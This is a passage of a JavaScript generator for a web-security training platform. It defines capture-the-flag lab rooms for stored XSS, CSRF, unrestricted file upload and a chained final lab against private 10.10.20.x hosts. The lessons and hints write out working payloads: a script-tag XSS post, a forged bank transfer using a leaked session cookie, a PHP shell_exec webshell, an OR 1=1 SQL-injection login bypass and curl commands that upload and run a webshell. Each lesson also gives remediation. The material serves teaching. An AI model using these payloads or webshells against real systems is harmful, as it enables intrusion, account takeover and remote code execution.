      { id: 'obj-comment', hints: ['POST /guestbook with author and message fields.', 'curl -X POST -d "author=test&message=hello" http://10.10.20.16/guestbook'], cost: 3 },
      { id: 'obj-stored', hints: ['The admin review page renders every comment.', 'Post a message that contains <script>...', 'Then visit http://10.10.20.16/admin'], cost: 5 },
    ],
    vulns: [
      { id: 'xss-stored', name: 'Stored Cross-Site Scripting', desc: 'Guestbook comments are stored and later rendered unescaped on the admin review page, so a script payload persists and executes for the admin.', severity: 'high', category: 'xss', location: '/guestbook', exploitAction: 'Post a comment containing <script>, then visit /admin to capture the flag.', flagId: 'flag-xss-stored' },
    ],
    lesson: `# Cross-Site Scripting (Stored)

## Concept: stored vs reflected

**Reflected** XSS lives only in a URL. **Stored** XSS is **persistent**: the payload is written to a database (a comment, a profile field, a forum post) and rendered later for anyone who views it — including admins.

That makes stored XSS far more dangerous. A single planted payload can hit every visitor.

## Concept: the attack flow

1. Attacker posts a comment containing \`<script>...\`.
2. The server saves it **unsanitized**.
3. When an admin loads the review page, the payload executes in the admin browser.
4. The script steals the admin session (or triggers admin-only actions).

## Exercise

1. Post a normal comment:
   \`\`\`
   curl -X POST -d "author=tester&message=hello" http://10.10.20.16/guestbook
   \`\`\`
2. Plant the payload:
   \`\`\`
   curl -X POST -d "author=attacker&message=<script>alert('xss')</script>" http://10.10.20.16/guestbook
   \`\`\`
3. Trigger the admin page:
   \`\`\`
   curl http://10.10.20.16/admin
   \`\`\`
   Your payload fired in the admin review and the flag appears.

## Remediation

- **Sanitize input** on the server: allowlist tags/attributes.
- **Encode output** everywhere user content is rendered.
- CSP + cookie HttpOnly/Secure limit the damage of any XSS.

## Recap

- Stored XSS persists and spreads to every viewer.
- Combine server-side sanitization with output encoding and CSP.
- Never render user content unescaped, even "trusted" roles.
`,
  },

  // =====================================================================
  // 8. CSRF
  // =====================================================================
  {
    slug: 'csrf',
    id: 'room-csrf',
    name: 'Cross-Site Request Forgery',
    host: 'csrf-lab', ip: '10.10.20.17', difficulty: 'medium', points: 120,
    desc: "CSRF tricks the browser into sending forged requests with the victim's cookies. Forge a money transfer that the server accepts because it never checks where the request came from.",
    tags: ['web', 'csrf', 'request-forgery', 'owasp'],
    outcomes: ['Explain how CSRF abuses ambient browser credentials', 'Replay a victim session cookie in a forged request', 'Identify missing CSRF defenses (tokens, SameSite, origin checks)', 'Implement anti-CSRF protections'],
    template: 'vuln-csrf',
    templateConfig: `appName: "ACME Bank"
flag: "${FLAG_CSRF}"
victimSession: "victim-abc123"`,
    db: DB_NONE,
    objectives: [
      { id: 'obj-bank', title: 'Explore the banking app', desc: 'Fetch the transfer page and learn the victim session cookie from its debug output.', type: 'command-executed', target: 'curl http://10.10.20.17/', points: 40 },
      { id: 'obj-csrf', title: 'Forge a transfer as the victim', desc: "Submit a transfer request carrying the victim's session cookie and capture the flag.", type: 'flag-captured', target: 'flag-csrf', points: 80 },
    ],
    flags: [
      { id: 'flag-csrf', name: 'CSRF Flag', value: FLAG_CSRF, points: 80, location: 'Returned by /transfer when a forged request succeeds with the victim session' },
    ],
    hints: [
      { id: 'obj-bank', hints: ['curl http://10.10.20.17/', 'The transfer page shows the victim session cookie in debug info: victim-abc123.'], cost: 3 },
      { id: 'obj-csrf', hints: ['The POST /transfer handler checks only the session cookie.', 'Send the victim cookie with the request:', 'curl -X POST -b "session=victim-abc123" -d "to=attacker&amount=1000" http://10.10.20.17/transfer'], cost: 5 },
    ],
    vulns: [
      { id: 'csrf-transfer', name: 'Cross-Site Request Forgery on Transfer', desc: 'The transfer endpoint trusts the session cookie and performs state changes without a CSRF token, SameSite flag, or origin check.', severity: 'high', category: 'csrf', location: '/transfer', exploitAction: 'Send a forged transfer request carrying the victim session cookie to capture the flag.', flagId: 'flag-csrf' },
    ],
    lesson: `# Cross-Site Request Forgery (CSRF)

## Concept: the browser does the sending

When you visit a site, your browser attaches your cookies automatically. An attacker page cannot read your cookies, but it does not need to — it can make your browser **send** a request to a site you are logged into.

CSRF = forcing the victim browser to perform an action it did not intend, using the victim's own credentials.

## Concept: what the server checks

The transfer endpoint in this lab checks only:

- The request carries the victim session cookie.

It never checks:
- A CSRF token
- Origin / Referer headers
- SameSite cookie behavior

So an attacker page (or a hand-crafted request) can move money as the logged-in victim.

## Exercise

1. Read the app: \`curl http://10.10.20.17/\` — the transfer page leaks the victim session cookie: \`victim-abc123\`.
2. Forge the transfer:
   \`\`\`
   curl -X POST -b "session=victim-abc123" -d "to=attacker&amount=1000" http://10.10.20.17/transfer
   \`\`\`
   The server accepts it and reveals the flag.

## Remediation

- **CSRF tokens**: server-generated, bound to the session, required on state-changing requests.
- Set **SameSite=Lax/Strict** on cookies.
- Validate the **Origin** header server-side.
- Use re-authentication for sensitive actions (password/2FA checks).

## Recap

- CSRF rides on ambient cookies the browser sends automatically.
- State-changing requests need an unpredictable token the attacker cannot forge.
- SameSite and Origin checks close the door the tokens protect.
`,
  },

  // =====================================================================
  // 9. File Upload Vulnerabilities
  // =====================================================================
  {
    slug: 'file-upload-vulnerabilities',
    id: 'room-file-upload-vulnerabilities',
    name: 'File Upload Vulnerabilities',
    host: 'upload-lab', ip: '10.10.20.18', difficulty: 'medium', points: 120,
    desc: 'The upload feature does not filter file types. Upload a PHP webshell, then call it with a command parameter to execute code on the server and read the flag.',
    tags: ['web', 'file-upload', 'webshell', 'rce', 'owasp'],
    outcomes: ['Identify unrestricted file upload', 'Upload a webshell payload', 'Execute commands through the uploaded file', 'Apply extension allowlists and content validation'],
    template: 'vuln-file-upload',
    templateConfig: `appName: "Upload Center"
flag: "${FLAG_FILEUPLOAD}"`,
    db: DB_NONE,
    objectives: [
      { id: 'obj-upload', title: 'Upload a file', desc: 'Upload a PHP file through the upload form.', type: 'command-executed', target: '10.10.20.18/upload', points: 40 },
      { id: 'obj-rce', title: 'Execute code via the webshell', desc: 'Fetch the uploaded file with a command parameter to execute it and capture the flag.', type: 'flag-captured', target: 'flag-upload', points: 80 },
    ],
    flags: [
      { id: 'flag-upload', name: 'Webshell Flag', value: FLAG_FILEUPLOAD, points: 80, location: 'Returned by a .php webshell when it is executed' },
    ],
    hints: [
      { id: 'obj-upload', hints: ['The form posts filename and content to /upload.', "curl -X POST -d \"filename=shell.php&content=<?php echo 'hello';?>\" http://10.10.20.18/upload"], cost: 3 },
      { id: 'obj-rce', hints: ['Uploads are served from /uploads/.', '.php files execute when fetched with a cmd parameter.', 'curl "http://10.10.20.18/uploads/shell.php?cmd=whoami"'], cost: 5 },
    ],
    vulns: [
      { id: 'unrestricted-file-upload', name: 'Unrestricted File Upload Leading to RCE', desc: 'The upload endpoint stores any filename without extension or content checks, and .php files are served and executed, giving an attacker remote code execution.', severity: 'critical', category: 'rce', location: '/upload', exploitAction: 'Upload a .php file and request it with a cmd parameter to execute code and retrieve the flag.', flagId: 'flag-upload' },
    ],
    lesson: `# File Upload Vulnerabilities

## Concept: what can go wrong

File upload is one of the most dangerous features to build. A server that:

- trusts the client-provided filename and extension,
- stores the file inside the web root,
- and serves it back,

allows an attacker to upload **arbitrary content**, including code.

## Concept: the webshell

A webshell is a tiny script that runs whatever command you pass it:

    <?php echo shell_exec($_GET['cmd']); ?>

If a server executes \`.php\` files, uploading this turns the upload form into a remote terminal.

## Exercise

1. Upload a webshell:
   \`\`\`
   curl -X POST -d "filename=shell.php&content=<?php echo 'owned';?>" http://10.10.20.18/upload
   \`\`\`
2. Execute it:
   \`\`\`
   curl "http://10.10.20.18/uploads/shell.php?cmd=whoami"
   \`\`\`
   The response includes the flag.

## Remediation

- **Extension allowlist** (e.g. only png/jpg/pdf) + verify the file **content** (magic bytes).
- Store uploads **outside the web root**; serve via a handler that never executes scripts.
- Randomize file names; drop execute permissions.
- Scan uploads for malware and enforce size limits.

## Recap

- Unrestricted upload = the app becomes a code-execution primitive.
- Allowlist extensions, verify content, and serve uploads as inert files.
- Never store untrusted files in an executable location.
`,
  },

  // =====================================================================
  // 10. Web Exploitation Final Lab
  // =====================================================================
  {
    slug: 'web-exploitation-lab',
    id: 'room-web-exploitation-lab',
    name: 'Web Exploitation Final Lab',
    host: 'final-lab', ip: '10.10.20.19', difficulty: 'hard', points: 240,
    desc: 'The capstone: chain everything. Bypass the login with SQL injection, walk through the access control you unlocked, upload a webshell, and execute it for the final flag.',
    tags: ['web', 'sqli', 'access-control', 'file-upload', 'rce', 'capstone', 'owasp'],
    outcomes: ['Chain multiple web vulnerabilities', 'Bypass authentication with SQL injection', 'Use granted access to reach restricted functions', 'Execute code through an uploaded webshell'],
    template: 'vuln-final-lab',
    templateConfig: `appName: "GlobalBank Internal"
flagAdmin: "${FLAG_FINAL_ADMIN}"
flagRce: "${FLAG_FINAL_RCE}"
database: webapp`,
    db: DB_WEBAPP,
    objectives: [
      { id: 'obj-bypass', title: 'Bypass the admin login', desc: 'Use SQL injection to log in as admin and unlock the admin console.', type: 'flag-captured', target: 'flag-final-admin', points: 90 },
      { id: 'obj-upload', title: 'Upload a webshell', desc: 'From the admin console, upload a PHP file.', type: 'command-executed', target: '10.10.20.19/upload', points: 60 },
      { id: 'obj-rce', title: 'Execute the webshell', desc: 'Fetch the uploaded file with a command parameter to execute it and capture the final flag.', type: 'flag-captured', target: 'flag-final-rce', points: 90 },
    ],
    flags: [
      { id: 'flag-final-admin', name: 'Final Lab Admin Flag', value: FLAG_FINAL_ADMIN, points: 90, location: 'Shown on the /admin console after a successful login bypass' },
      { id: 'flag-final-rce', name: 'Final Lab RCE Flag', value: FLAG_FINAL_RCE, points: 90, location: 'Returned by an uploaded .php webshell when executed' },
    ],
    hints: [
      { id: 'obj-bypass', hints: ['The login query concatenates your input.', "username=' OR 1=1 -- with any password.", 'POST it to /login, then visit /admin with the session cookie.'], cost: 5 },
      { id: 'obj-upload', hints: ['The admin console has a file manager.', 'POST filename and content to /upload with the admin cookie.'], cost: 4 },
      { id: 'obj-rce', hints: ['Upload shell.php with PHP content.', 'Fetch /uploads/shell.php?cmd=id to execute it.'], cost: 5 },
    ],
    vulns: [
      { id: 'final-sqli-bypass', name: 'SQL Injection Login Bypass', desc: 'The login query interpolates username and password, allowing an OR 1=1 bypass to become admin.', severity: 'critical', category: 'injection', location: '/login', exploitAction: 'Inject an OR 1=1 payload to log in as admin and reveal the admin flag.', flagId: 'flag-final-admin' },
      { id: 'final-unrestricted-upload', name: 'Unrestricted File Upload in Admin Console', desc: 'The admin file manager stores any file and serves .php files as executable code.', severity: 'critical', category: 'rce', location: '/upload', exploitAction: 'Upload a .php webshell and execute it with a cmd parameter for the RCE flag.', flagId: 'flag-final-rce' },
    ],
    lesson: `# Web Exploitation Final Lab

## Concept: chaining vulnerabilities

Real attacks are rarely a single bug. This lab combines three stages:

1. **SQL injection** to bypass authentication.
2. **Access control** to reach the admin file manager.
3. **Unrestricted file upload** to execute code.

Each stage grants the access you need for the next. This is how the OWASP Top 10 compounds in practice.

## Stage 1 — SQL injection login bypass

    POST /login   username=' OR 1=1 --   password=x

The query returns the first user (admin) and sets a session cookie. Visit /admin with that cookie to capture the first flag.

## Stage 2 — reach the file manager

The /admin page is only available to role=admin — which you now are. It hosts a file manager with no extension filtering.

## Stage 3 — webshell for RCE

Upload a .php file containing PHP, then request it with a command:

    curl "http://10.10.20.19/uploads/shell.php?cmd=whoami"

The executed file returns the final flag.

## Exercise

1. \`\`\`
   curl -X POST -d "username=' OR 1=1 --&password=x" http://10.10.20.19/login
   \`\`\`
2. \`\`\`
   curl -b "session=sess_admin" http://10.10.20.19/admin
   \`\`\`
3. \`\`\`
   curl -X POST -b "session=sess_admin" -d "filename=shell.php&content=<?php echo 'owned';?>" http://10.10.20.19/upload
   \`\`\`
4. \`\`\`
   curl -b "session=sess_admin" "http://10.10.20.19/uploads/shell.php?cmd=id"
   \`\`\`

## Remediation (apply every layer)

- Parameterized queries and no concatenation.
- Server-side authorization on every resource.
- Extension allowlists, content validation, and non-executable upload storage.

## Recap

- Attackers chain weak links; defenders must harden every layer.
- SQLi -> auth bypass -> admin features -> RCE is a classic kill chain.
`,
  },
];

// ============================================================================
// GENERATE
// ============================================================================
for (const room of rooms) {
  writeRoom(room);
}

console.log(`\nDone. Generated ${rooms.length} Batch-2 rooms under rooms/web/`);
